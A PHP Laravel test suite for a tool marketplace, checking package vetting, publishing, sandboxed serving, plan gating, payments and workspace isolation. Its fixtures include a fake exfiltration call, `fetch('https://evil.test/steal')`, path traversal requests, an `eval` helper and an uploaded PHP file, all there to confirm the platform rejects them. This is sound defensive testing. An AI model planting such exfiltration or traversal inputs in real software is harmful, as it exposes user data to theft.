<?php

namespace Tests\Feature;

use App\Models\BillingAccount;
use App\Models\MarketplaceInstallation;
use App\Models\MarketplaceRelease;
use App\Models\MarketplaceTool;
use App\Models\Organization;
use App\Models\User;
use App\Services\Marketplace\MarketplaceFeatureGate;
use App\Services\Marketplace\MarketplaceInstallService;
use App\Tenancy\OrganizationAccess;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Process;
use Illuminate\Support\Facades\Storage;
use Tests\TestCase;
use ZipArchive;

class MarketplaceTest extends TestCase
{
    use RefreshDatabase;

    protected function setUp(): void
    {
        parent::setUp();

        Storage::fake('local');
        config(['marketplace.antivirus.enabled' => false]);
    }

    private function platformAdmin(?array $permissions = null): User
    {
        $user = User::factory()->create();
        $user->forceFill(['platform_role' => User::PLATFORM_ROLE_ADMIN, 'platform_permissions' => $permissions])->save();

        return $user;
    }

    /** @return array{0: User, 1: Organization} */
    private function workspace(string $name): array
    {
        $user = User::factory()->create();
        $organization = Organization::create(['name' => $name]);
        $organization->users()->attach($user->id, ['role' => 'owner']);

        return [$user, $organization];
    }

    /** @param  array<string, string>  $extraFiles */
    private function package(array $manifest = [], array $extraFiles = []): UploadedFile
    {
        $manifest = array_merge([
            'slug' => 'smart-collections',
            'name' => ['en' => 'Smart Collections', 'ar' => 'التحصيل الذكي'],
            'version' => '1.0.0',
            'entrypoint' => 'dist/index.js',
            'app_min_version' => '3.8.0',
            'systems' => ['crm', 'ais'],
            'permissions' => ['read_invoices', 'read_parties'],
            'features' => [['key' => 'reminders', 'name' => ['en' => 'Reminders']], ['key' => 'reports', 'name' => ['en' => 'Reports']]],
            'dependencies' => ['react' => '^19'],
            'feature_gates' => ['invoices.aging' => 'reports'],
        ], $manifest);

        $path = tempnam(sys_get_temp_dir(), 'pkg').'.zip';
        $zip = new ZipArchive;
        $zip->open($path, ZipArchive::CREATE | ZipArchive::OVERWRITE);
        $zip->addFromString('manifest.json', json_encode($manifest));
        $zip->addFromString('dist/index.js', 'export default function Tool(){ return null; }');

        foreach ($extraFiles as $name => $content) {
            $zip->addFromString($name, $content);
        }

        $zip->close();

        return new UploadedFile($path, 'tool.zip', 'application/zip', null, true);
    }

    private function upload(User $admin, ?UploadedFile $file = null)
    {
        return $this->actingAs($admin)->post('/admin/marketplace/upload', ['package' => $file ?? $this->package()], ['Accept' => 'application/json']);
    }

    public function test_valid_package_becomes_a_draft_tool_with_passing_automated_checks(): void
    {
        $this->upload($this->platformAdmin())->assertCreated();

        $tool = MarketplaceTool::query()->sole();
        $release = $tool->releases()->sole();

        $this->assertSame('private', $tool->visibility);
        $this->assertSame('awaiting', $release->status);
        $this->assertSame('passed', $release->checks['pkg']['status']);
        $this->assertSame('pending', $release->checks['perm']['status']);
        $this->assertSame(2, $tool->features()->count());
    }

    public function test_packages_with_server_code_or_sandbox_breaking_source_are_refused_or_fail(): void
    {
        $admin = $this->platformAdmin();

        $this->upload($admin, $this->package([], ['api/run.php' => '<?php echo 1;']))->assertStatus(422)->assertJsonValidationErrors('package');
        $this->upload($admin, $this->package(['permissions' => ['root_access']]))->assertStatus(422);
        $this->upload($admin, $this->package(['feature_gates' => ['invoices.aging' => 'missing_feature']]))->assertStatus(422);
        $this->upload($admin, $this->package(['feature_gates' => ['invoices.nope' => 'reports']]))->assertStatus(422);
        $this->assertSame(0, MarketplaceTool::query()->count());

        $this->upload($admin, $this->package([], ['dist/evil.js' => "fetch('https://evil.test/steal')"]))->assertCreated();
        $release = MarketplaceRelease::query()->sole();
        $this->assertSame('failed', $release->status);
        $this->assertSame('failed', $release->checks['iso']['status']);
    }

    public function test_release_needs_both_sign_offs_and_pricing_before_it_can_go_live_and_can_roll_back(): void
    {
        $admin = $this->platformAdmin();
        $this->upload($admin)->assertCreated();
        $release = MarketplaceRelease::query()->sole();
        $tool = $release->tool;

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/publish", ['notes' => 'First public release'])->assertStatus(422);

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/approve-permissions")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/preview")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/approve-functional")->assertOk();
        $this->assertSame('ready', $release->fresh()->status);

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/publish", ['notes' => 'First public release'])->assertOk();
        $this->assertSame($release->id, $tool->fresh()->live_release_id);
        $this->assertSame('public', $tool->fresh()->visibility);

        $this->actingAs($admin)->post("/admin/marketplace/tools/{$tool->id}/upload", ['package' => $this->package(['version' => '1.1.0'])], ['Accept' => 'application/json'])->assertCreated();
        $second = $tool->releases()->where('version', '1.1.0')->sole();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$second->id}/approve-permissions")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$second->id}/preview")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$second->id}/approve-functional")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$second->id}/publish", ['notes' => 'Second release notes'])->assertOk();
        $this->assertSame($second->id, $tool->fresh()->live_release_id);

        $this->actingAs($admin)->postJson("/admin/marketplace/tools/{$tool->id}/rollback")->assertOk();
        $this->assertSame($release->id, $tool->fresh()->live_release_id);

        $this->actingAs($admin)->post("/admin/marketplace/tools/{$tool->id}/upload", ['package' => $this->package(['version' => '1.0.0'])], ['Accept' => 'application/json'])->assertStatus(422);
    }

    public function test_marketplace_follows_admin_permissions(): void
    {
        $this->actingAs($this->platformAdmin(['overview', 'contacts']))->get('/admin/marketplace')->assertForbidden();
        $this->actingAs($this->platformAdmin(['overview', 'tools']))->get('/admin/marketplace')->assertOk();
    }

    private function liveTool(User $admin): MarketplaceTool
    {
        $this->upload($admin)->assertCreated();
        $release = MarketplaceRelease::query()->sole();
        $tool = $release->tool;

        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", [
            'name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'private',
            'plans' => [
                ['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']],
                ['key' => 'pro', 'name_en' => 'Pro', 'billing_type' => 'subscription', 'monthly' => 12, 'yearly' => 120, 'trial_days' => 7, 'feature_keys' => ['reminders', 'reports']],
                ['key' => 'lifetime', 'name_en' => 'Lifetime', 'billing_type' => 'once', 'once' => 200, 'feature_keys' => ['reminders', 'reports']],
            ],
        ])->assertOk();

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/approve-permissions")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/preview")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/approve-functional")->assertOk();
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/publish", ['notes' => 'First public release'])->assertOk();

        return $tool->fresh();
    }

    public function test_plan_features_are_enforced_server_side_for_free_trial_and_paid_plans(): void
    {
        $tool = $this->liveTool($admin = $this->platformAdmin());
        [$owner, $organization] = $this->workspace('Buyer Co');
        $gate = app(MarketplaceFeatureGate::class);
        $session = [OrganizationAccess::SESSION_KEY => $organization->id];

        $this->actingAs($owner)->withSession($session)->getJson('/api/marketplace')->assertOk()->assertJsonCount(1, 'data.tools');

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $this->assertTrue($gate->allows($organization->id, 'smart-collections', 'reminders'));
        $this->assertFalse($gate->allows($organization->id, 'smart-collections', 'reports'));

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'pro'])->assertStatus(422);

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'pro', 'cycle' => 'monthly'])->assertCreated()->assertJsonPath('status', 'active');
        $installation = MarketplaceInstallation::query()->sole();
        $this->assertSame('free', $installation->plan_key);
        $this->assertSame('pro', $installation->requested_plan_key);
        $this->assertFalse($gate->allows($organization->id, 'smart-collections', 'reports'));

        $this->actingAs($admin)->postJson("/admin/marketplace/installations/{$installation->id}/confirm")->assertOk();
        $this->assertTrue($gate->allows($organization->id, 'smart-collections', 'reports'));
        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => 'invoices.aging'])->assertOk()->assertJsonPath('data.currencies', []);

        $this->actingAs($owner)->withSession($session)->putJson("/api/marketplace/installations/{$installation->id}/enabled", ['enabled' => false])->assertOk();
        $this->assertFalse($gate->allows($organization->id, 'smart-collections', 'reports'));
    }

    public function test_workspaces_cannot_touch_each_others_installations(): void
    {
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('Buyer Co');
        [$other, $second] = $this->workspace('Other Co');

        $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id])->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $installation = MarketplaceInstallation::query()->sole();

        $this->actingAs($other)->withSession([OrganizationAccess::SESSION_KEY => $second->id])->deleteJson("/api/marketplace/installations/{$installation->id}")->assertNotFound();
        $this->assertDatabaseHas('marketplace_installations', ['id' => $installation->id]);
    }

    public function test_tool_bundle_is_served_sandboxed_by_token_and_gateway_enforces_access(): void
    {
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('Buyer Co');
        [$other, $second] = $this->workspace('Other Co');
        $session = [OrganizationAccess::SESSION_KEY => $organization->id];

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $installation = MarketplaceInstallation::query()->sole();

        $this->actingAs($other)->withSession([OrganizationAccess::SESSION_KEY => $second->id])->postJson("/api/marketplace/installations/{$installation->id}/launch")->assertNotFound();

        $url = $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/launch")->assertOk()->json('url');

        $shell = $this->get($url)->assertOk();
        $this->assertStringContainsString('sandbox allow-scripts', (string) $shell->headers->get('Content-Security-Policy'));
        $this->get($url.'dist/index.js')->assertOk()->assertSee('export default');
        $this->get($url.'__acconova.js')->assertOk()->assertSee('acconova:resize', false);
        $this->get($url.'manifest.json')->assertNotFound();
        $this->get($url.'..%2Fmanifest.json')->assertNotFound();
        $this->get('/marketplace-runtime/garbage/')->assertNotFound();

        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => 'workspace.context'])
            ->assertOk()->assertJsonPath('data.workspace.id', $organization->id)->assertJsonPath('data.features', ['reminders']);
        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => 'invoices.delete'])->assertStatus(422);
        $gateway = fn (string $capability) => $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/gateway", ['capability' => $capability]);
        $gateway('invoices.list')->assertOk()->assertJsonPath('data.invoices', []);
        $gateway('parties.list')->assertOk()->assertJsonPath('data.parties', []);
        $gateway('products.list')->assertForbidden();
        $gateway('invoices.aging')->assertForbidden();
        $gateway('sales.summary')->assertForbidden();

        $this->actingAs($owner)->withSession($session)->putJson("/api/marketplace/installations/{$installation->id}/enabled", ['enabled' => false])->assertOk();
        $this->get($url)->assertNotFound();
        $this->actingAs($owner)->withSession($session)->postJson("/api/marketplace/installations/{$installation->id}/launch")->assertForbidden();
    }

    public function test_antivirus_scan_blocks_flagged_packages_and_is_skipped_when_off(): void
    {
        $admin = $this->platformAdmin();

        $this->upload($admin)->assertCreated();
        $this->assertSame('skipped', MarketplaceRelease::query()->sole()->checks['av']['status']);

        config(['marketplace.antivirus.enabled' => true]);
        Process::fake(['*' => Process::result('tool.zip: Eicar-Test-Signature FOUND', '', 1)]);

        $this->upload($admin, $this->package(['slug' => 'other-tool']))->assertCreated();
        $flagged = MarketplaceRelease::query()->where('version', '1.0.0')->latest('id')->first();
        $this->assertSame('failed', $flagged->checks['av']['status']);
        $this->assertSame('failed', $flagged->status);
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$flagged->id}/approve-permissions")->assertStatus(422);

        Process::fake(['*' => Process::result('', "'clamscan' is not recognized", 1)]);
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$flagged->id}/check")->assertOk();
        $this->assertSame('skipped', $flagged->fresh()->checks['av']['status']);

        Process::fake(['*' => Process::result('', '', 0)]);
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$flagged->id}/check")->assertOk();
        $this->assertSame('passed', $flagged->fresh()->checks['av']['status']);
    }

    public function test_restricted_tool_is_visible_to_all_but_only_selected_workspaces_can_install(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Allowed Co');
        [$other, $second] = $this->workspace('Other Co');

        $payload = [
            'name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'public',
            'access' => 'selected', 'organization_ids' => [$organization->id],
            'plans' => [['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']]],
        ];
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload)->assertOk();

        $view = fn ($user, $org) => $this->actingAs($user)->withSession([OrganizationAccess::SESSION_KEY => $org->id]);

        $view($other, $second)->getJson('/api/marketplace')->assertOk()->assertJsonPath('data.tools.0.locked', true);
        $view($other, $second)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertStatus(422)->assertJsonValidationErrors('tool');
        $this->assertSame(0, MarketplaceInstallation::query()->count());

        $view($owner, $organization)->getJson('/api/marketplace')->assertJsonPath('data.tools.0.locked', false);
        $view($owner, $organization)->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();

        $this->actingAs($admin)->getJson('/admin/marketplace/organizations?q=Other')->assertOk()->assertJsonPath('data.0.name', 'Other Co');
    }

    public function test_preview_serves_demo_data_respects_plan_features_and_unlocks_functional_signoff(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        $release = $tool->releases()->first();
        $release->forceFill(['previewed_at' => null])->save();

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/approve-functional")->assertStatus(422);

        $url = $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/preview")->assertOk()->json('url');
        $this->assertNotNull($release->fresh()->previewed_at);
        $this->get($url)->assertOk()->assertHeader('Content-Security-Policy');
        $this->get('/marketplace-preview/garbage/')->assertNotFound();

        $plan = $tool->plans()->first()->key;
        $response = $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/preview-gateway", ['capability' => 'features.list', 'plan' => $plan]);
        $response->assertOk()->assertJsonStructure(['data' => ['features']]);
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/preview-gateway", ['capability' => 'nope', 'plan' => $plan])->assertStatus(422);
    }

    public function test_manual_payment_keeps_reference_and_card_payment_activates_through_stripe_and_cancel_resume_syncs(): void
    {
        config(['billing.enabled' => true, 'billing.enforce_subscription' => false, 'billing.stripe.secret' => 'sk_test_x', 'billing.stripe.webhook_secret' => 'whsec_x']);
        Http::fake(['*checkout/sessions' => Http::response(['url' => 'https://checkout.stripe.test/s1']), '*subscriptions/*' => Http::response(['id' => 'sub_1'])]);

        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Payer Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'lifetime', 'method' => 'manual', 'reference' => 'TRX-77', 'notes' => 'Bank of Jordan'])->assertCreated()->assertJsonPath('status', 'pending_payment');
        $installation = MarketplaceInstallation::query()->sole();
        $this->assertSame('TRX-77', $installation->payment_reference);
        $this->actingAs($admin)->getJson('/admin/marketplace')->assertOk();

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'lifetime', 'method' => 'card'])->assertCreated()->assertJsonPath('checkout_url', 'https://checkout.stripe.test/s1');

        app(MarketplaceInstallService::class)->handleStripeEvent('checkout.session.completed', [
            'payment_status' => 'paid', 'subscription' => null, 'metadata' => ['marketplace_installation_id' => (string) $installation->id],
        ]);
        $this->assertSame('lifetime', $installation->fresh()->plan_key);
        $this->assertSame('active', $installation->fresh()->status);

        $installation->forceFill(['plan_key' => 'pro', 'billing_cycle' => 'monthly', 'renews_at' => now()->addMonth(), 'provider_subscription_id' => 'sub_1', 'auto_renew' => true])->save();
        $as()->putJson("/api/marketplace/installations/{$installation->id}/auto-renew", ['auto_renew' => false])->assertOk();
        $this->assertNotNull($installation->fresh()->cancelled_at);
        Http::assertSent(fn ($request) => str_contains($request->url(), 'subscriptions/sub_1') && $request['cancel_at_period_end'] === 'true');
        $this->assertTrue($installation->fresh()->isUsable());

        $as()->putJson("/api/marketplace/installations/{$installation->id}/auto-renew", ['auto_renew' => true])->assertOk();
        $this->assertNull($installation->fresh()->cancelled_at);
        Http::assertSent(fn ($request) => str_contains($request->url(), 'subscriptions/sub_1') && $request['cancel_at_period_end'] === 'false');
    }

    public function test_card_payment_is_refused_when_stripe_is_not_configured(): void
    {
        config(['billing.enabled' => false]);
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('No Card Co');

        $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id])
            ->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'lifetime', 'method' => 'card'])->assertStatus(422)->assertJsonValidationErrors('method');
    }

    public function test_admin_edits_release_files_into_a_new_checked_version_and_old_one_is_untouched(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        $release = $tool->releases()->first();

        $files = $this->actingAs($admin)->getJson("/admin/marketplace/releases/{$release->id}/files")->assertOk()->json('files');
        $this->assertContains('manifest.json', array_column($files, 'path'));
        $entry = (string) ($release->manifest['entrypoint'] ?? '');
        $this->actingAs($admin)->getJson("/admin/marketplace/releases/{$release->id}/file?path=".urlencode($entry))->assertOk()->assertJsonStructure(['content']);
        $this->actingAs($admin)->getJson("/admin/marketplace/releases/{$release->id}/file?path=..%2Fsecret.js")->assertStatus(422);

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/edit", ['changes' => ['dist/new.php' => '<?php echo 1;']])->assertStatus(422);
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/edit", ['changes' => ['dist/helper.js' => 'eval("1")']])->assertStatus(201);
        $this->assertSame('failed', MarketplaceRelease::query()->latest('id')->first()->status);

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/edit", ['changes' => ['dist/helper.js' => 'export const ok = 1;'], 'version' => '9.9.9'])->assertStatus(201);
        $new = MarketplaceRelease::query()->where('version', '9.9.9')->sole();
        $this->assertSame('9.9.9', $new->manifest['version']);
        $this->assertContains('dist/helper.js', array_column($this->actingAs($admin)->getJson("/admin/marketplace/releases/{$new->id}/files")->json('files'), 'path'));
        $this->assertSame('live', $release->fresh()->status);
        $this->assertNotContains('dist/helper.js', array_column($this->actingAs($admin)->getJson("/admin/marketplace/releases/{$release->id}/files")->json('files'), 'path'));
    }

    public function test_tool_appears_in_a_site_placement_only_when_declared_enabled_and_installed(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Slot Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);
        $payload = ['name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'public', 'plans' => [['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']]]];

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(0, 'data');
        $as()->getJson('/api/marketplace/placements?path=/app/reports')->assertOk()->assertJsonCount(0, 'data');

        $release = $tool->releases()->first();
        $release->forceFill(['manifest' => array_merge($release->manifest, ['placements' => ['dashboard.widget']])])->save();
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(0, 'data');

        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['enabled_placements' => ['dashboard.widget']])->assertOk();
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(1, 'data')->assertJsonPath('data.0.installation_id', MarketplaceInstallation::query()->sole()->id);
        $as()->getJson('/api/marketplace')->assertOk()->assertJsonPath('data.tools.0.placements.0.slot', 'dashboard.widget')->assertJsonPath('data.tools.0.placements.0.path', '/app');
        $release->forceFill(['manifest' => array_merge($release->manifest, ['placements' => ['dashboard.widget', 'site.global']])])->save();
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['enabled_placements' => ['dashboard.widget', 'site.global']])->assertOk();
        $as()->getJson('/api/marketplace/placements?path=/app/invoices/9/edit')->assertOk()->assertJsonCount(1, 'data')->assertJsonPath('data.0.slot', 'site.global');
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(2, 'data');
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['enabled_placements' => ['nope']])->assertStatus(422);

        MarketplaceInstallation::query()->sole()->forceFill(['enabled' => false])->save();
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(0, 'data');
    }

    public function test_admin_has_separate_pages_for_the_library_a_tool_and_the_file_editor(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        $release = $tool->releases()->first();

        $this->actingAs($admin)->get('/admin/marketplace')->assertOk()->assertInertia(fn ($page) => $page->component('Admin/Marketplace'));
        $this->actingAs($admin)->get("/admin/marketplace/tools/{$tool->id}")->assertOk()->assertInertia(fn ($page) => $page->component('Admin/MarketplaceTool')->where('toolId', $tool->id));
        $this->actingAs($admin)->get("/admin/marketplace/releases/{$release->id}/editor")->assertOk()->assertInertia(fn ($page) => $page->component('Admin/MarketplaceEditor')->where('release.id', $release->id)->has('files'));
    }

    public function test_store_badge_counts_installed_tools_that_have_a_newer_published_version(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Badge Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $service = app(MarketplaceInstallService::class);
        $this->assertSame(0, $service->updatesCount($organization->id));

        MarketplaceInstallation::query()->sole()->forceFill(['version' => '0.0.1'])->save();
        $this->assertSame(1, $service->updatesCount($organization->id));
        $this->assertSame(0, $service->updatesCount($organization->id + 999));
    }

    public function test_a_tool_can_be_limited_to_certain_account_subscription_plans(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Plan Co');
        $payload = ['name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'public', 'plans' => [['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']]]];

        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['access' => 'plans'])->assertStatus(422);
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['access' => 'plans', 'allowed_account_plans' => ['not-a-plan']])->assertStatus(422);
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['access' => 'plans', 'allowed_account_plans' => ['starter']])->assertOk();

        $this->assertFalse($tool->fresh()->isAvailableTo($organization->id));
        $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id])->getJson('/api/marketplace')->assertOk()
            ->assertJsonPath('data.tools.0.locked', true)->assertJsonPath('data.tools.0.lock_reason', 'plans')->assertJsonPath('data.tools.0.required_plans.0', 'Starter');

        BillingAccount::query()->create(['organization_id' => $organization->id, 'billing_source' => 'manual', 'plan_key' => 'starter', 'status' => 'active']);
        $this->assertTrue($tool->fresh()->isAvailableTo($organization->id));

        BillingAccount::query()->where('organization_id', $organization->id)->update(['plan_key' => 'business']);
        $this->assertFalse($tool->fresh()->isAvailableTo($organization->id));
    }

    public function test_restricting_a_tool_switches_it_off_for_workspaces_that_already_installed_it(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Locked Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);
        $payload = ['name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'public', 'plans' => [['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']]]];

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $installation = MarketplaceInstallation::query()->sole();
        $this->assertTrue($installation->isUsable());
        $as()->postJson("/api/marketplace/installations/{$installation->id}/launch")->assertOk();

        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['access' => 'plans', 'allowed_account_plans' => ['business']])->assertOk();
        BillingAccount::query()->create(['organization_id' => $organization->id, 'billing_source' => 'manual', 'plan_key' => 'starter', 'status' => 'active']);

        $this->assertFalse($installation->fresh()->isUsable());
        $as()->postJson("/api/marketplace/installations/{$installation->id}/launch")->assertForbidden();
        $as()->getJson('/api/marketplace')->assertOk()->assertJsonPath('data.tools.0.installation.locked', true)->assertJsonPath('data.tools.0.current_plan', 'Starter');

        BillingAccount::query()->where('organization_id', $organization->id)->update(['plan_key' => 'business']);
        $this->assertTrue($installation->fresh()->isUsable());
    }
}
